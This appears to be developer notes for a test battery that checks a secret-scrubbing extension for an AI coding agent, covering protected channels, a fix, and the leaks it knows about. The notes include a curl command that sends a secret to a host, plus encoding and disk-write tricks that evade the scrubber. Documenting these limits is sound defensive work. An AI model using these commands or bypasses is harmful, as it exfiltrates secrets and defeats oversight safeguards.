# Leak-test battery notes

Run: `test/battery.sh [protected|controls|bypass|all]` (headless pi turn per case,
unique canary secret, scans stdout/stderr, session JSONL, and the outgoing provider
payload recorded by `test/recorder.ts`).

## Channels tested and result

| Channel | Case | Result |
|---|---|---|
| bash stdout | `echo '{{secret:s}}'` | protected, output is placeholder |
| secrets file read via bash | `cat secrets.json` | protected, values scrubbed |
| `read` tool file content | file containing secret | protected, placeholder returned |
| `grep` tool output | matching line with secret | protected |
| user prompt paste | raw secret in prompt | protected, stored/sent as placeholder |
| context file (AGENTS.md) | secret in system prompt | protected in payload + session after `before_agent_start` scrub |

Controls (same cases without the extension) each produced 2–4 canary hits, so the
detector is not blind.

## Known bypasses (confirmed leaks by design)

- **Encoding**: `base64`, `rev`, split characters hide the exact string from the scrubber.
- **Disk write**: `echo {{secret:s}} > leak.txt` writes the real secret to disk; a later
  commit/push would leak it.
- **Exfiltration**: any command can send the substituted value to the network
  (`curl http://host/{{secret:s}}`). Substitution must give the command the secret.
- **Argv**: the substituted command is passed to `bash -c`, so the real value is visible
  to same-user `ps` / `/proc/<pid>/cmdline` for the life of the process.
- **Short values**: values under 4 chars are skipped by the scrubber.

## Fix found by the battery

Initial run leaked a context-file secret into the session JSONL (pi persists the
system prompt/context sections alongside the scrubbed payload). Added a
`before_agent_start` handler scrubbing both `event.systemPrompt` and
`event.systemPromptOptions`; re-run passed.
